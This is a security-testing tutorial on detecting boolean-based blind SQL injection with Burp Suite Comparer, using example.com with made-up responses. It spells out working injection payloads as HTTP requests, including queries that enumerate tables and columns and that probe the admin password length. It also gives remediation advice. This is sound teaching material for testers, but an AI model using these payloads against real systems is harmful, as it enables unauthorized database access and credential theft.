# Blind SQL Injection Detection Example

This example demonstrates how to use Burp Suite Comparer to detect blind SQL injection vulnerabilities by comparing response differences.

## Scenario

You suspect a search parameter might be vulnerable to blind SQL injection, but the application doesn't return obvious error messages. You need to detect subtle differences in responses.

## Step-by-Step Process

### 1. Establish Baseline

First, capture a normal request:

```http
GET /search?query=admin HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0...
Cookie: sessionid=abc123
```

**Baseline Response:**
```http
HTTP/1.1 200 OK
Content-Length: 1234
Content-Type: text/html

<html>
<body>
<h1>Search Results</h1>
<p>Found 1 user matching 'admin'</p>
<div class="results">
  <div class="user">Admin User</div>
</div>
</body>
</html>
```

### 2. Test Boolean-Based Blind SQLi

#### Test 1: True Condition
Send request with always-true condition:

```http
GET /search?query=admin' AND '1'='1 HTTP/1.1
Host: example.com
```

**Response (True Condition):**
```http
HTTP/1.1 200 OK
Content-Length: 1234
Content-Type: text/html

<html>
<body>
<h1>Search Results</h1>
<p>Found 1 user matching 'admin' AND '1'='1'</p>
<div class="results">
  <div class="user">Admin User</div>
</div>
</body>
</html>
```

#### Test 2: False Condition
Send request with always-false condition:

```http
GET /search?query=admin' AND '1'='2 HTTP/1.1
Host: example.com
```

**Response (False Condition):**
```http
HTTP/1.1 200 OK
Content-Length: 1156
Content-Type: text/html

<html>
<body>
<h1>Search Results</h1>
<p>No users found matching 'admin' AND '1'='2'</p>
<div class="results">
</div>
</body>
</html>
```

### 3. Send to Comparer

1. **Send True Condition Response**: Right-click → "Send to Comparer"
2. **Send False Condition Response**: Right-click → "Send to Comparer"
3. **Go to Comparer Tab**: View the comparison queue

### 4. Perform Comparison

**Comparer Interface:**
```
Item 1: Response to admin' AND '1'='1
Item 2: Response to admin' AND '1'='2

[Compare] button
```

Click "Compare" to view side-by-side differences.

### 5. Analyze Differences

**Comparison Results:**

**Left Side (True Condition):**
```html
<p>Found 1 user matching 'admin' AND '1'='1'</p>
<div class="results">
  <div class="user">Admin User</div>
</div>
```

**Right Side (False Condition):**
```html
<p>No users found matching 'admin' AND '1'='2'</p>
<div class="results">
</div>
```

**Key Differences Highlighted:**
- **Content Length**: 1234 vs 1156 bytes (78 byte difference)
- **Message Text**: "Found 1 user" vs "No users found"
- **Results Div**: Contains user data vs empty
- **Response Structure**: Same HTML structure, different content

### 6. Confirm Vulnerability

The consistent differences between true and false conditions indicate:

**Vulnerability Confirmed:**
- Application processes SQL logic operators
- Different responses for true/false conditions
- Predictable response patterns
- No input sanitization

### 7. Advanced Testing

#### Test Database Structure
Compare responses to extract information:

**Test 1: Check Table Existence**
```http
GET /search?query=admin' AND (SELECT COUNT(*) FROM users)>0-- HTTP/1.1
```

**Test 2: Check Column Existence**
```http
GET /search?query=admin' AND (SELECT COUNT(password) FROM users)>0-- HTTP/1.1
```

**Comparison Analysis:**
- If both return "true" response: Both table and column exist
- If first true, second false: Table exists, column doesn't
- If both false: Table doesn't exist or syntax error

#### Test Data Extraction
**Extract Admin Password Length:**

**Request 1:**
```http
GET /search?query=admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin')>5-- HTTP/1.1
```

**Request 2:**
```http
GET /search?query=admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin')>10-- HTTP/1.1
```

**Comparer Analysis:**
- Compare responses to determine password length range
- Use binary search approach for efficiency

### 8. Pattern Recognition

**Consistent Indicators:**

**True Condition Response:**
- Content-Length: ~1234 bytes
- Contains: "Found 1 user"
- Results div populated
- Response time: ~200ms

**False Condition Response:**
- Content-Length: ~1156 bytes
- Contains: "No users found"
- Empty results div
- Response time: ~180ms

### 9. Automated Detection Script

Based on Comparer analysis, create detection logic:

```python
def detect_blind_sqli(base_response, true_response, false_response):
    # Compare content lengths
    if len(true_response) != len(false_response):
        return "Potential SQLi: Different response lengths"
    
    # Compare response content
    if "Found 1 user" in true_response and "No users found" in false_response:
        return "Confirmed SQLi: Boolean-based blind injection"
    
    return "No SQLi detected"
```

## What This Demonstrates

- **Subtle Difference Detection**: Identifying non-obvious response variations
- **Pattern Analysis**: Recognizing consistent behavioral differences
- **Vulnerability Confirmation**: Using response comparison for proof
- **Systematic Testing**: Methodical approach to blind injection testing

## Expected Results

**Vulnerable Application:**
- Consistent differences between true/false conditions
- Predictable response patterns
- Information leakage through response variations
- Exploitable for data extraction

**Secure Application:**
- Identical responses regardless of SQL logic
- Proper input sanitization
- No information disclosure
- Consistent error handling

## Security Implications

**Risk Assessment:**
- **High Risk**: Clear boolean-based blind SQL injection
- **Data Exposure**: Potential for complete database extraction
- **Authentication Bypass**: Possible admin access
- **System Compromise**: Depending on database privileges

**Exploitation Potential:**
- Extract user credentials
- Enumerate database structure
- Access sensitive data
- Potentially gain system access

## Remediation Recommendations

1. **Parameterized Queries**: Use prepared statements
2. **Input Validation**: Sanitize all user inputs
3. **Error Handling**: Implement consistent error responses
4. **Least Privilege**: Limit database user permissions
5. **WAF Implementation**: Deploy web application firewall
6. **Regular Testing**: Perform security assessments

## Security Considerations

- Only test applications you own or have permission to test
- Be aware of potential data modification
- Document all findings for responsible disclosure
- Understand legal implications of testing
